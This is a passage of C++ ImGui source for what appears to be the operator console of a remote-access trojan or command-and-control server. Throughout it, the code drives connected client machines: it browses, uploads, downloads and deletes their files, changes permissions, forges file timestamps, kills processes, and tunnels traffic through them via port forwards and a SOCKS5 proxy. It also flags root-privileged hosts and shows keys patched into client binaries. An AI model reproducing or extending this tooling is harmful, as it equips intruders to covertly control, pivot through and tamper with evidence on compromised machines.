                                fseek(fp, 0, SEEK_END);
                                long fsize = ftell(fp);
                                fseek(fp, 0, SEEK_SET);
                                
                                if (fsize > 0) {
                                    // 构造远程路径
                                    std::string remote_path = std::string(tab_data.file_path);
                                    if (remote_path.back() != '/') remote_path += '/';
                                    remote_path += file.name;
                                    
                                    // 先发送路径信息
                                    g_server->SendPacket(client->sock, PKT_FILE_CHUNK, 
                                                        remote_path.c_str(), remote_path.length());
                                    
                                    // 分块上传
                                    uint32_t total_chunks = (fsize + CHUNK_SIZE - 1) / CHUNK_SIZE;
                                    std::vector<uint8_t> chunk_packet;
                                    chunk_packet.resize(sizeof(FileChunkHeader) + CHUNK_SIZE);
                                    
                                    for (uint32_t i = 0; i < total_chunks; i++) {
                                        size_t to_read = (i == total_chunks - 1) ? 
                                                       (fsize - i * CHUNK_SIZE) : CHUNK_SIZE;
                                        
                                        FileChunkHeader chunk_hdr;
                                        chunk_hdr.chunk_id = i;
                                        chunk_hdr.total_chunks = total_chunks;
                                        chunk_hdr.chunk_size = to_read;
                                        chunk_hdr.file_size = fsize;
                                        chunk_hdr.is_upload = 1;
                                        
                                        // 读取数据到缓冲区
                                        size_t nread = fread(chunk_packet.data() + sizeof(FileChunkHeader), 
                                                            1, to_read, fp);
                                        
                                        if (nread > 0) {
                                            // 复制头部到缓冲区
                                            memcpy(chunk_packet.data(), &chunk_hdr, sizeof(chunk_hdr));
                                            
                                            // 使用 SendPacket 发送（循环发送，保证完整性）
                                            if (g_server->SendPacket(client->sock, PKT_FILE_CHUNK,
                                                                    chunk_packet.data(), 
                                                                    sizeof(chunk_hdr) + nread) < 0) {
                                                tab_data.transfer_status = "[ERROR] Send failed";
                                                break;
                                            }
                                            
                                            // 更新进度
                                            int progress = ((i + 1) * 100) / total_chunks;
                                            tab_data.transfer_status = "Uploading " + file.name + 
                                                                      " (" + std::to_string(progress) + "%)";
                                            
                                            // 延迟避免发送太快导致客户端处理不过来
                                            std::this_thread::sleep_for(std::chrono::milliseconds(50));
                                        } else {
                                            tab_data.transfer_status = "[ERROR] Read failed";
                                            break;
                                        }
                                    }
                                    
                                    tab_data.transfer_status = "[OK] Uploaded " + file.name;
                                    
                                    // 刷新远程文件列表
                                    std::this_thread::sleep_for(std::chrono::milliseconds(500));
                                    g_server->RequestFileList(client->id, tab_data.file_path);
                                }
                                fclose(fp);
                            } else {
                                tab_data.transfer_status = "[ERROR] Cannot open file";
                            }
                        }).detach();
                    }
                }
                ImGui::EndPopup();
            }
            
            ImGui::TableSetColumnIndex(1);
            if (!file.is_dir) {
                if (file.size < 1024) {
                    ImGui::Text("%llu B", file.size);
                } else if (file.size < 1024 * 1024) {
                    ImGui::Text("%.1f KB", file.size / 1024.0);
                } else {
                    ImGui::Text("%.1f MB", file.size / (1024.0 * 1024.0));
                }
            } else {
                ImGui::Text("<DIR>");
            }
            
            ImGui::TableSetColumnIndex(2);
            ImGui::Text("%s", file.is_dir ? "DIR" : "FILE");
        }
        
        ImGui::EndTable();
    }
    
            ImGui::EndChild();
            
    ImGui::SameLine();
    
    // ===== 右面板：远程文件 =====
    ImGui::BeginChild("RemotePanel", ImVec2(0, 0), true);
    
    ImGui::TextColored(ImVec4(1.0f, 0.8f, 0.4f, 1.0f), "Remote Files");
    ImGui::SameLine(ImGui::GetContentRegionAvail().x - 150);
    if (ImGui::SmallButton("Parent##remote")) {
        std::string parent_path = tab_data.file_path;
        size_t pos = parent_path.find_last_of('/');
        if (pos != std::string::npos && pos > 0) {
            parent_path = parent_path.substr(0, pos);
        } else {
            parent_path = "/";
        }
        strncpy_s(tab_data.file_path, parent_path.c_str(), sizeof(tab_data.file_path) - 1);
        g_server->RequestFileList(client->id, parent_path);
    }
    ImGui::SameLine();
    if (ImGui::SmallButton("Refresh##remote")) {
        g_server->RequestFileList(client->id, tab_data.file_path);
    }
    
    ImGui::Separator();
    
            ImGui::PushItemWidth(-80);
    if (ImGui::InputText("##remotepath", tab_data.file_path, sizeof(tab_data.file_path),
                                ImGuiInputTextFlags_EnterReturnsTrue)) {
        g_server->RequestFileList(client->id, tab_data.file_path);
            }
            ImGui::PopItemWidth();
            ImGui::SameLine();
    if (ImGui::Button("Go", ImVec2(70, 0))) {
        g_server->RequestFileList(client->id, tab_data.file_path);
    }
    
    ImGui::Spacing();
    
    // 解析并显示远程文件
    if (parsed_remote_files.find(client->id) == parsed_remote_files.end() || 
        parsed_remote_files[client->id].empty()) {
        parsed_remote_files[client->id] = ParseLsOutput(client->file_list);
    }
    
    // 当文件列表更新时重新解析
    static std::map<uint32_t, std::string> last_file_lists;
    if (last_file_lists[client->id] != client->file_list) {
        parsed_remote_files[client->id] = ParseLsOutput(client->file_list);
        last_file_lists[client->id] = client->file_list;
    }
    
    auto& remote_files = parsed_remote_files[client->id];
    
    // 用于对话框的静态变量
    static std::map<uint32_t, std::string> selected_file_for_chmod;
    static std::map<uint32_t, std::string> selected_file_for_touch;
    static std::map<uint32_t, std::string> selected_file_path;
    static bool show_chmod_dialog = false;
    static bool show_touch_dialog = false;
    static uint32_t dialog_client_id = 0;
    
    if (ImGui::BeginTable("RemoteFiles", 4, ImGuiTableFlags_Borders | ImGuiTableFlags_RowBg | 
                                            ImGuiTableFlags_ScrollY | ImGuiTableFlags_Resizable)) {
        ImGui::TableSetupColumn("Name", ImGuiTableColumnFlags_WidthStretch);
        ImGui::TableSetupColumn("Permissions", ImGuiTableColumnFlags_WidthFixed, 100);
        ImGui::TableSetupColumn("Size", ImGuiTableColumnFlags_WidthFixed, 80);
        ImGui::TableSetupColumn("Modified", ImGuiTableColumnFlags_WidthFixed, 100);
        ImGui::TableHeadersRow();
        
        for (auto& file : remote_files) {
            if (file.name == "." || file.name == "total") continue;
            
            ImGui::TableNextRow();
            ImGui::TableSetColumnIndex(0);
            
            if (file.is_dir) {
                if (ImGui::Selectable(("[DIR] " + file.name).c_str(), false, 
                                     ImGuiSelectableFlags_SpanAllColumns | 
                                     ImGuiSelectableFlags_AllowDoubleClick)) {
                    if (ImGui::IsMouseDoubleClicked(0)) {
                        std::string new_path;
                        if (file.name == "..") {
                            std::string current = tab_data.file_path;
                            size_t pos = current.find_last_of('/');
                            new_path = (pos > 0) ? current.substr(0, pos) : "/";
                        } else {
                            new_path = std::string(tab_data.file_path);
                            if (new_path.back() != '/') new_path += '/';
                            new_path += file.name;
                        }
                        strncpy_s(tab_data.file_path, new_path.c_str(), sizeof(tab_data.file_path) - 1);
                        g_server->RequestFileList(client->id, new_path);
                    }
                }
            } else {
                ImGui::Selectable(file.name.c_str(), false, 
                                 ImGuiSelectableFlags_SpanAllColumns);
            }
            
            // 右键菜单
            if (ImGui::BeginPopupContextItem()) {
                if (!file.is_dir && ImGui::MenuItem("Download")) {
                    // 检查文件大小（提示）
                    if (file.size > 10*1024*1024) {
                        tab_data.transfer_status = "[ERROR] File too large (max 10MB)";
                    } else {
                        std::string full_path = std::string(tab_data.file_path);
                        if (full_path.back() != '/') full_path += '/';
                        full_path += file.name;
                        
                        tab_data.transfer_status = "Downloading " + file.name + "...";
                        g_server->DownloadFile(client->id, full_path);
                        
                        // 等待下载完成并保存（使用分块传输）
                        std::thread([client, file, local_path, &tab_data]() {
                            uint32_t last_received = 0;
                            int timeout_count = 0;
                            
                            // 最多等待300次 * 100ms = 30秒
                            for (int i = 0; i < 300; ++i) {
                                std::this_thread::sleep_for(std::chrono::milliseconds(100));
                                
                                // 检查是否有新块到达
                                if (client->download_received_chunks > last_received) {
                                    last_received = client->download_received_chunks;
                                    timeout_count = 0;
                                    
                                    // 更新进度
                                    if (client->download_total_chunks > 0) {
                                        int progress = (client->download_received_chunks * 100) / 
                                                      client->download_total_chunks;
                                        tab_data.transfer_status = "Downloading " + file.name + 
                                                                  " (" + std::to_string(progress) + "%)";
                                    }
                                    
                                    // 检查是否完成
                                    if (client->download_received_chunks >= client->download_total_chunks &&
                                        client->download_total_chunks > 0) {
                                        // 检查是否是错误消息
                                        if (client->downloaded_file.size() < 20 &&
                                            memcmp(client->downloaded_file.data(), "ERROR", 5) == 0) {
                                            tab_data.transfer_status = "[ERROR] Download failed";
                                        } else {
                                            std::string save_path = local_path + "\\" + file.name;
                                            FILE* fp = fopen(save_path.c_str(), "wb");
                                            if (fp) {
                                                fwrite(client->downloaded_file.data(), 1, 
                                                      client->downloaded_file.size(), fp);
                                                fclose(fp);
                                                tab_data.transfer_status = "[OK] Downloaded " + file.name;
                                                std::cout << "[+] File saved: " << save_path << std::endl;
                                            } else {
                                                tab_data.transfer_status = "[ERROR] Cannot save file";
                                            }
                                        }
                                        client->downloaded_file.clear();
                                        client->download_received_chunks = 0;
                                        client->download_total_chunks = 0;
                                        break;
                                    }
                                } else {
                                    timeout_count++;
                                    // 5秒没有新数据就超时
                                    if (timeout_count > 50) {
                                        tab_data.transfer_status = "[ERROR] Download timeout";
                                        client->downloaded_file.clear();
                                        client->download_received_chunks = 0;
                                        client->download_total_chunks = 0;
                                        break;
                                    }
                                }
                            }
                        }).detach();
                    }
                }
                if (ImGui::MenuItem("Delete")) {
                    std::string full_path = std::string(tab_data.file_path);
                    if (full_path.back() != '/') full_path += '/';
                    full_path += file.name;
                    
                    tab_data.transfer_status = "Deleting " + file.name + "...";
                    g_server->DeleteFile(client->id, full_path);
                    
                    // 刷新文件列表
                    std::thread([client, &tab_data]() {
                        std::this_thread::sleep_for(std::chrono::milliseconds(500));
                        g_server->RequestFileList(client->id, tab_data.file_path);
                        tab_data.transfer_status = "[OK] Deleted";
                    }).detach();
                }
                
                ImGui::Separator();
                
                if (ImGui::MenuItem("Change Permissions...")) {
                    std::string full_path = std::string(tab_data.file_path);
                    if (full_path.back() != '/') full_path += '/';
                    full_path += file.name;
                    
                    selected_file_for_chmod[client->id] = file.name;
                    selected_file_path[client->id] = full_path;
                    show_chmod_dialog = true;
                    dialog_client_id = client->id;
                }
                
                if (ImGui::MenuItem("Change Timestamp...")) {
                    std::string full_path = std::string(tab_data.file_path);
                    if (full_path.back() != '/') full_path += '/';
                    full_path += file.name;
                    
                    selected_file_for_touch[client->id] = file.name;
                    selected_file_path[client->id] = full_path;
                    show_touch_dialog = true;
                    dialog_client_id = client->id;
                }
                
                ImGui::EndPopup();
            }
            
            ImGui::TableSetColumnIndex(1);
            ImGui::Text("%s", file.permissions.c_str());
            
            ImGui::TableSetColumnIndex(2);
            if (!file.is_dir) {
                if (file.size < 1024) {
                    ImGui::Text("%llu B", file.size);
                } else if (file.size < 1024 * 1024) {
                    ImGui::Text("%.1f KB", file.size / 1024.0);
                } else {
                    ImGui::Text("%.1f MB", file.size / (1024.0 * 1024.0));
                }
            } else {
                ImGui::Text("<DIR>");
            }
            
            ImGui::TableSetColumnIndex(3);
            ImGui::Text("%s", file.modified_time.c_str());
        }
        
        ImGui::EndTable();
    }
    
    ImGui::EndChild();
    
    // Chmod对话框（在循环外显示）
    if (show_chmod_dialog && dialog_client_id == client->id) {
        ImGui::OpenPopup("ChmodDialog");
        show_chmod_dialog = false;
    }
    
    static char chmod_mode[16] = "755";
    if (ImGui::BeginPopupModal("ChmodDialog", NULL, ImGuiWindowFlags_AlwaysAutoResize)) {
        ImGui::Text("Change file permissions");
        ImGui::Separator();
        ImGui::Spacing();
        
        ImGui::Text("File: %s", selected_file_for_chmod[client->id].c_str());
        ImGui::Spacing();
        
        ImGui::Text("Mode (octal):");
            ImGui::SameLine();
        ImGui::SetNextItemWidth(100);
        ImGui::InputText("##chmod_mode", chmod_mode, sizeof(chmod_mode));
        ImGui::SameLine();
        ImGui::TextDisabled("(?)");
        if (ImGui::IsItemHovered()) {
            ImGui::SetTooltip(
                "Examples:\n"
                "  755 = rwxr-xr-x (owner: rwx, group: r-x, other: r-x)\n"
                "  644 = rw-r--r-- (owner: rw-, group: r--, other: r--)\n"
                "  777 = rwxrwxrwx (all: rwx)"
            );
        }
        
        ImGui::Spacing();
        ImGui::Separator();
        ImGui::Spacing();
        
        if (ImGui::Button("Apply", ImVec2(120, 0))) {
            FileChmodPacket chmod_pkt;
            memset(&chmod_pkt, 0, sizeof(chmod_pkt));
            strncpy_s(chmod_pkt.path, selected_file_path[client->id].c_str(), sizeof(chmod_pkt.path) - 1);
            chmod_pkt.mode = std::strtoul(chmod_mode, nullptr, 8); // 八进制转换
            
            g_server->SendPacket(client->sock, PKT_FILE_CHMOD_REQ, &chmod_pkt, sizeof(chmod_pkt));
            tab_data.transfer_status = "Changing permissions...";
            
            ImGui::CloseCurrentPopup();
        }
        ImGui::SameLine();
        if (ImGui::Button("Cancel", ImVec2(120, 0))) {
            ImGui::CloseCurrentPopup();
        }
        
        ImGui::EndPopup();
    }
    
    // Touch对话框（在循环外显示）
    if (show_touch_dialog && dialog_client_id == client->id) {
        ImGui::OpenPopup("TouchDialog");
        show_touch_dialog = false;
    }
    
    static char touch_time[32] = "";
    static int touch_mode = 0; // 0=current, 1=custom
    if (ImGui::BeginPopupModal("TouchDialog", NULL, ImGuiWindowFlags_AlwaysAutoResize)) {
        ImGui::Text("Change file timestamp");
        ImGui::Separator();
            ImGui::Spacing();
            
        ImGui::Text("File: %s", selected_file_for_touch[client->id].c_str());
            ImGui::Spacing();
            
        ImGui::RadioButton("Use current time", &touch_mode, 0);
        ImGui::RadioButton("Use specific time", &touch_mode, 1);
        
        if (touch_mode == 1) {
            ImGui::Text("Timestamp (Unix):");
            ImGui::SameLine();
            ImGui::SetNextItemWidth(200);
            ImGui::InputText("##touch_time", touch_time, sizeof(touch_time));
            ImGui::SameLine();
            ImGui::TextDisabled("(?)");
            if (ImGui::IsItemHovered()) {
                ImGui::SetTooltip(
                    "Unix timestamp in seconds\n"
                    "Leave empty for current time\n\n"
                    "Example: 1609459200 = 2021-01-01 00:00:00 UTC"
                );
            }
        }
        
        ImGui::Spacing();
        ImGui::Separator();
        ImGui::Spacing();
        
        if (ImGui::Button("Apply", ImVec2(120, 0))) {
            FileTouchPacket touch_pkt;
            memset(&touch_pkt, 0, sizeof(touch_pkt));
            strncpy_s(touch_pkt.path, selected_file_path[client->id].c_str(), sizeof(touch_pkt.path) - 1);
            
            uint64_t timestamp;
            if (touch_mode == 0 || strlen(touch_time) == 0) {
                timestamp = (uint64_t)time(NULL);
            } else {
                timestamp = std::strtoull(touch_time, nullptr, 10);
            }
            
            touch_pkt.atime = timestamp;
            touch_pkt.mtime = timestamp;
            
            g_server->SendPacket(client->sock, PKT_FILE_TOUCH_REQ, &touch_pkt, sizeof(touch_pkt));
            tab_data.transfer_status = "Changing timestamp...";
            
            ImGui::CloseCurrentPopup();
            }
            ImGui::SameLine();
        if (ImGui::Button("Cancel", ImVec2(120, 0))) {
            ImGui::CloseCurrentPopup();
        }
        
        ImGui::EndPopup();
    }
    
    // 显示传输状态
    if (!tab_data.transfer_status.empty()) {
            ImGui::Spacing();
        ImGui::Separator();
        ImGui::TextColored(ImVec4(0.0f, 1.0f, 0.5f, 1.0f), "%s", tab_data.transfer_status.c_str());
        
        // 3秒后清除成功/失败消息
        static std::map<uint32_t, std::chrono::steady_clock::time_point> status_times;
        if (tab_data.transfer_status.find("[OK]") != std::string::npos || 
            tab_data.transfer_status.find("[ERROR]") != std::string::npos) {
            if (status_times.find(client->id) == status_times.end()) {
                status_times[client->id] = std::chrono::steady_clock::now();
            } else {
                auto elapsed = std::chrono::steady_clock::now() - status_times[client->id];
                if (elapsed > std::chrono::seconds(3)) {
                    tab_data.transfer_status.clear();
                    status_times.erase(client->id);
                }
            }
        } else {
            status_times.erase(client->id);
        }
    }
}

void RenderPortForwardTab(std::shared_ptr<Client> client) {
            ImGui::Spacing();
            
    if (!client || !g_server) {
        ImGui::Text("Error: No client or server");
        return;
    }
    
    ImGui::TextColored(ImVec4(0.5f, 1.0f, 0.5f, 1.0f), "Client: %u (%s@%s)", 
                       client->id, client->username.c_str(), client->hostname.c_str());
    ImGui::Spacing();
    ImGui::Separator();
    ImGui::Spacing();
    
    // 添加新转发
    ImGui::Text("Add New Port Forward:");
    
    static char listen_port[16] = "8080";
    static char target_host[256] = "127.0.0.1";
    static char target_port[16] = "80";
    static int type = 0;
    
    ImGui::RadioButton("Local (Server listens)", &type, 0);
            ImGui::SameLine();
    ImGui::TextDisabled("(?)");
    if (ImGui::IsItemHovered()) {
        ImGui::SetTooltip("Server opens a port, forwards traffic to target via client");
            }
    
    ImGui::RadioButton("Remote (Client listens)", &type, 1);
            ImGui::SameLine();
    ImGui::TextDisabled("(?)");
    if (ImGui::IsItemHovered()) {
        ImGui::SetTooltip("Client opens a port, forwards traffic to target via server");
    }
    
    ImGui::Spacing();
    ImGui::PushItemWidth(150);
    ImGui::InputText("Listen Port", listen_port, sizeof(listen_port));
    ImGui::InputText("Target Host", target_host, sizeof(target_host));
    ImGui::InputText("Target Port", target_port, sizeof(target_port));
    ImGui::PopItemWidth();
    
    ImGui::Spacing();
    if (ImGui::Button("Start Forward", ImVec2(120, 0))) {
        uint16_t lport = (uint16_t)atoi(listen_port);
        uint16_t tport = (uint16_t)atoi(target_port);
        
        if (lport > 0 && tport > 0 && strlen(target_host) > 0) {
            uint32_t tid = g_server->StartPortForward(client->id, (uint8_t)type, lport, target_host, tport);
            if (tid > 0) {
                char msg[256];
                snprintf(msg, sizeof(msg), "Started forward %u: %s:%u -> %s:%u", 
                        tid, (type == 0 ? "localhost" : "client"), lport, target_host, tport);
                AddEventLog(msg, ImVec4(0, 1, 0, 1));
            } else {
                AddEventLog("Failed to start forward", ImVec4(1, 0, 0, 1));
            }
        }
            }
            
            ImGui::Spacing();
            ImGui::Separator();
    ImGui::Spacing();
    ImGui::Text("Active Forwards:");
            ImGui::Spacing();
            
    // 获取并显示转发列表
    auto forwards = g_server->GetPortForwards();
    
    bool found = false;
    for (const auto& fwd : forwards) {
        if (fwd.client_id != client->id) continue;
        found = true;
        
        ImGui::PushID(fwd.tunnel_id);
        ImGui::AlignTextToFramePadding();
        ImGui::Text("#%u", fwd.tunnel_id);
        ImGui::SameLine();
        
        if (fwd.type == 0) {
            ImGui::TextColored(ImVec4(0, 1, 0, 1), "LOCAL");
        } else {
            ImGui::TextColored(ImVec4(0, 0.5f, 1, 1), "REMOTE");
        }
        
        ImGui::SameLine();
        ImGui::Text(":%u -> %s:%u [%zu conns]", 
                   fwd.listen_port, fwd.target_host.c_str(), fwd.target_port, fwd.connection_count);
        
        ImGui::SameLine();
        if (ImGui::SmallButton("Stop")) {
            g_server->StopPortForward(fwd.tunnel_id);
            char msg[128];
            snprintf(msg, sizeof(msg), "Stopped forward %u", fwd.tunnel_id);
            AddEventLog(msg, ImVec4(1, 0.5f, 0, 1));
        }
        
        ImGui::PopID();
    }
    
    if (!found) {
        ImGui::TextDisabled("No active forwards for this client");
    }
}

void RenderSocks5Tab(std::shared_ptr<Client> client) {
    ImGui::Spacing();
    ImGui::Text("SOCKS5 Proxy");
    ImGui::Separator();
            ImGui::Spacing();
            
    if (!client || !g_server) {
        ImGui::Text("Error: No client or server");
        return;
    }
    
    ImGui::TextColored(ImVec4(0.5f, 1.0f, 0.5f, 1.0f), "Client: %u (%s@%s)", 
                       client->id, client->username.c_str(), client->hostname.c_str());
    ImGui::Spacing();
    
    ImGui::TextWrapped("SOCKS5 proxy allows you to route all network traffic through the client machine. "
                       "Configure your browser or applications to use this SOCKS5 proxy.");
    ImGui::Spacing();
    ImGui::Separator();
    ImGui::Spacing();
    
    // 启动SOCKS5代理
    static char socks5_port[16] = "1080";
    
    ImGui::Text("SOCKS5 Proxy Settings:");
    ImGui::Spacing();
    
    ImGui::PushItemWidth(150);
    ImGui::InputText("Listen Port", socks5_port, sizeof(socks5_port));
            ImGui::PopItemWidth();
    
    ImGui::SameLine();
    ImGui::TextDisabled("(?)");
    if (ImGui::IsItemHovered()) {
        ImGui::SetTooltip("Port on server where SOCKS5 proxy will listen");
    }
            
            ImGui::Spacing();
            
    if (ImGui::Button("Start SOCKS5 Proxy", ImVec2(150, 0))) {
        uint16_t port = (uint16_t)atoi(socks5_port);
        if (port > 0) {
            auto socks5_server = g_server->GetSocks5Server();
            if (socks5_server) {
                uint32_t proxy_id = socks5_server->StartProxy(client->id, port);
                if (proxy_id > 0) {
                    char msg[256];
                    snprintf(msg, sizeof(msg), "SOCKS5 proxy started on port %u (proxy_id=%u)", port, proxy_id);
                    AddEventLog(msg, ImVec4(0, 1, 0, 1));
                    
                    // 通知客户端
                    Socks5StartPacket pkt;
                    pkt.proxy_id = proxy_id;
                    pkt.listen_port = port;
                    g_server->SendPacket(client->sock, PKT_SOCKS5_START, &pkt, sizeof(pkt));
                } else {
                    AddEventLog("Failed to start SOCKS5 proxy", ImVec4(1, 0, 0, 1));
                }
            }
        }
            }
            
            ImGui::Spacing();
            ImGui::Separator();
            ImGui::Spacing();
            
    // 显示活跃的SOCKS5代理
    ImGui::Text("Active SOCKS5 Proxies:");
    ImGui::Spacing();
    
    auto socks5_server = g_server->GetSocks5Server();
    if (socks5_server) {
        auto proxies = socks5_server->GetProxies();
        bool found = false;
        
        for (const auto& pair : proxies) {
            Socks5Proxy* proxy = pair.second;
            if (proxy->client_id != client->id) continue;
            
            found = true;
            
            ImGui::PushID(proxy->proxy_id);
            ImGui::AlignTextToFramePadding();
            ImGui::Text("Proxy #%u", proxy->proxy_id);
            ImGui::SameLine();
            ImGui::TextColored(ImVec4(0, 1, 0, 1), "Port %u", proxy->listen_port);
            ImGui::SameLine();
            ImGui::Text("[%zu conns]", proxy->connections.size());
            ImGui::SameLine();
            
            if (ImGui::SmallButton("Stop")) {
                socks5_server->StopProxy(proxy->proxy_id);
                char msg[128];
                snprintf(msg, sizeof(msg), "Stopped SOCKS5 proxy %u", proxy->proxy_id);
                AddEventLog(msg, ImVec4(1, 0.5f, 0, 1));
            }
            
            ImGui::PopID();
        }
        
        if (!found) {
            ImGui::TextDisabled("No active SOCKS5 proxies for this client");
        }
    }
    
    ImGui::Spacing();
    ImGui::Separator();
    ImGui::Spacing();
    
    ImGui::TextColored(ImVec4(0, 1, 1, 1), "Usage Instructions:");
    ImGui::Spacing();
    ImGui::BulletText("Configure your browser to use SOCKS5 proxy: 127.0.0.1:%s", socks5_port);
    ImGui::BulletText("Firefox: Settings -> Network Settings -> Manual proxy configuration");
    ImGui::BulletText("Chrome: Use extension like 'Proxy SwitchyOmega'");
    ImGui::BulletText("Command line: curl --socks5 127.0.0.1:%s http://example.com", socks5_port);
    ImGui::Spacing();
    
    ImGui::TextColored(ImVec4(1, 1, 0, 1), "Note:");
    ImGui::TextWrapped("All traffic will be routed through the client machine. "
                       "The client will make connections on your behalf. "
                       "Check Events tab for connection status.");
}

void RenderInfoTab(std::shared_ptr<Client> client) {
    ImGui::Spacing();
    
    // 基本信息
    ImGui::TextColored(ImVec4(0.5f, 1.0f, 0.5f, 1.0f), "Basic Information");
    ImGui::Separator();
    ImGui::Spacing();
    
    ImGui::Text("Client ID: %d", client->id);
    ImGui::Text("IP Address: %s", client->ip.c_str());
    ImGui::Text("Hostname: %s", client->hostname.c_str());
    ImGui::Text("Username: %s", client->username.c_str());
    ImGui::Text("PID: %u", client->pid);
    ImGui::Text("OS: %s", client->os_info.c_str());
    
    char time_buf[64];
    struct tm tm_info;
    localtime_s(&tm_info, &client->connect_time);
    strftime(time_buf, sizeof(time_buf), "%Y-%m-%d %H:%M:%S", &tm_info);
    ImGui::Text("Connected: %s", time_buf);
    
    time_t uptime = time(NULL) - client->connect_time;
    ImGui::Text("Uptime: %lld seconds", (long long)uptime);
    
    ImGui::Spacing();
    ImGui::Separator();
    ImGui::Spacing();
    
    // 系统详细信息
    ImGui::TextColored(ImVec4(0.5f, 1.0f, 0.5f, 1.0f), "System Information");
    ImGui::SameLine();
    if (ImGui::Button("Refresh##sysinfo")) {
        g_server->SendPacket(client->sock, PKT_SYSINFO_REQ, nullptr, 0);
    }
    ImGui::Separator();
    ImGui::Spacing();
    
    if (client->sysinfo_loaded) {
        // CPU信息
        ImGui::BulletText("CPU: %s", client->sysinfo.cpu_model);
        ImGui::BulletText("CPU Cores: %u", client->sysinfo.cpu_cores);
        
        // 内存信息
        float mem_used_percent = client->sysinfo.mem_total > 0 ? 
            ((client->sysinfo.mem_total - client->sysinfo.mem_available) * 100.0f / client->sysinfo.mem_total) : 0;
        ImGui::BulletText("Memory: %.2f GB / %.2f GB (%.1f%% used)", 
            (client->sysinfo.mem_total - client->sysinfo.mem_available) / 1024.0f / 1024.0f,
            client->sysinfo.mem_total / 1024.0f / 1024.0f,
            mem_used_percent);
        
        // 磁盘信息
        float disk_used_percent = client->sysinfo.disk_total > 0 ?
            ((client->sysinfo.disk_total - client->sysinfo.disk_available) * 100.0f / client->sysinfo.disk_total) : 0;
        ImGui::BulletText("Disk: %.2f GB / %.2f GB (%.1f%% used)",
            (client->sysinfo.disk_total - client->sysinfo.disk_available) / 1024.0f / 1024.0f,
            client->sysinfo.disk_total / 1024.0f / 1024.0f,
            disk_used_percent);
        
        // 权限
        ImGui::BulletText("Privilege: %s", client->sysinfo.is_root ? "ROOT" : "User");
        if (client->sysinfo.is_root) {
            ImGui::SameLine();
            ImGui::TextColored(ImVec4(1, 0, 0, 1), "[HIGH PRIVILEGE]");
        }
        
        // 网络接口
        ImGui::BulletText("Network IPs: %s", client->sysinfo.ip_addresses);
        
        // 内核版本
        ImGui::BulletText("Kernel: %s", client->sysinfo.kernel_version);
    } else {
        ImGui::TextColored(ImVec4(1, 1, 0, 1), "System information not loaded. Click 'Refresh' to load.");
    }
    
    ImGui::Spacing();
    ImGui::Separator();
    ImGui::Spacing();
    
    // 备注
    ImGui::TextColored(ImVec4(0.5f, 1.0f, 0.5f, 1.0f), "Notes");
    ImGui::Separator();
    ImGui::Spacing();
    
    static std::map<uint32_t, char[256]> note_bufs;
    if (note_bufs.find(client->id) == note_bufs.end()) {
        strncpy_s(note_bufs[client->id], client->note.c_str(), 255);
    }
    ImGui::InputTextMultiline("##note", note_bufs[client->id], sizeof(note_bufs[client->id]), ImVec2(-1, 60));
    if (ImGui::Button("Save Note")) {
        client->note = note_bufs[client->id];
        // 保存到配置文件
        std::string section = "Client_" + std::to_string(client->id);
        g_config->Set(section, "IP", client->ip);
        g_config->Set(section, "Hostname", client->hostname);
        g_config->Set(section, "Note", client->note);
        g_config->Save();
    }
    
    ImGui::Spacing();
    ImGui::Separator();
    ImGui::Spacing();
    
    ImGui::Text("Communication Key: %s", client->comm_key.c_str());
    ImGui::TextColored(ImVec4(0.7f, 0.7f, 0.7f, 1.0f), 
                      "Note: Key was patched into client binary at build time");
}

void RenderProcessTab(std::shared_ptr<Client> client) {
    ImGui::Spacing();
    
    // 进程管理
    ImGui::TextColored(ImVec4(0.5f, 1.0f, 0.5f, 1.0f), "Process Management");
    ImGui::SameLine();
    if (ImGui::Button("Refresh Processes")) {
        g_server->SendPacket(client->sock, PKT_PROCESS_LIST_REQ, nullptr, 0);
    }
    ImGui::Separator();
    ImGui::Spacing();
    
    if (client->process_list_loaded && !client->process_list.empty()) {
        ImGui::Text("Total Processes: %zu", client->process_list.size());
        ImGui::Spacing();
        
        // 搜索框
        static char search_filter[128] = "";
        ImGui::SetNextItemWidth(300);
        ImGui::InputText("Search", search_filter, sizeof(search_filter));
        ImGui::SameLine();
        ImGui::TextDisabled("(?)");
        if (ImGui::IsItemHovered()) {
            ImGui::SetTooltip("Search by PID, user, or command name");
        }
        
        ImGui::Spacing();
        
        // 进程列表表格
        if (ImGui::BeginTable("ProcessTable", 5, ImGuiTableFlags_Borders | ImGuiTableFlags_RowBg | ImGuiTableFlags_ScrollY, ImVec2(0, 300))) {
            ImGui::TableSetupColumn("PID", ImGuiTableColumnFlags_WidthFixed, 80);
            ImGui::TableSetupColumn("User", ImGuiTableColumnFlags_WidthFixed, 100);
            ImGui::TableSetupColumn("PPID", ImGuiTableColumnFlags_WidthFixed, 80);
            ImGui::TableSetupColumn("Command", ImGuiTableColumnFlags_WidthStretch);
            ImGui::TableSetupColumn("Actions", ImGuiTableColumnFlags_WidthFixed, 100);
            ImGui::TableSetupScrollFreeze(0, 1);
            ImGui::TableHeadersRow();
            
            std::string search_str = search_filter;
            std::transform(search_str.begin(), search_str.end(), search_str.begin(), ::tolower);
            
            for (const auto& proc : client->process_list) {
                // 搜索过滤
                if (strlen(search_filter) > 0) {
                    std::string pid_str = std::to_string(proc.pid);
                    std::string user_str = proc.user;
                    std::string name_str = proc.name;
                    std::transform(user_str.begin(), user_str.end(), user_str.begin(), ::tolower);
                    std::transform(name_str.begin(), name_str.end(), name_str.begin(), ::tolower);
                    
                    if (pid_str.find(search_str) == std::string::npos &&
                        user_str.find(search_str) == std::string::npos &&
                        name_str.find(search_str) == std::string::npos) {
                        continue;
                    }
                }
                
                ImGui::TableNextRow();
                ImGui::TableNextColumn();
                ImGui::Text("%u", proc.pid);
                
                ImGui::TableNextColumn();
                ImGui::Text("%s", proc.user);
                
                ImGui::TableNextColumn();
                ImGui::Text("%u", proc.ppid);
                
                ImGui::TableNextColumn();
                ImGui::TextWrapped("%s", proc.name);
                
                ImGui::TableNextColumn();
                ImGui::PushID(proc.pid);
                if (ImGui::SmallButton("Kill")) {
                    ImGui::OpenPopup("KillConfirm");
                }
                
                if (ImGui::BeginPopup("KillConfirm")) {
                    ImGui::Text("Kill process %u?", proc.pid);
                    ImGui::Separator();
                    if (ImGui::Button("SIGTERM (15)")) {
                        ProcessKillPacket kill_pkt;
                        kill_pkt.pid = proc.pid;
                        kill_pkt.signal = 15;
                        g_server->SendPacket(client->sock, PKT_PROCESS_KILL, &kill_pkt, sizeof(kill_pkt));
                        ImGui::CloseCurrentPopup();
                    }
                    ImGui::SameLine();
                    if (ImGui::Button("SIGKILL (9)")) {
                        ProcessKillPacket kill_pkt;
                        kill_pkt.pid = proc.pid;
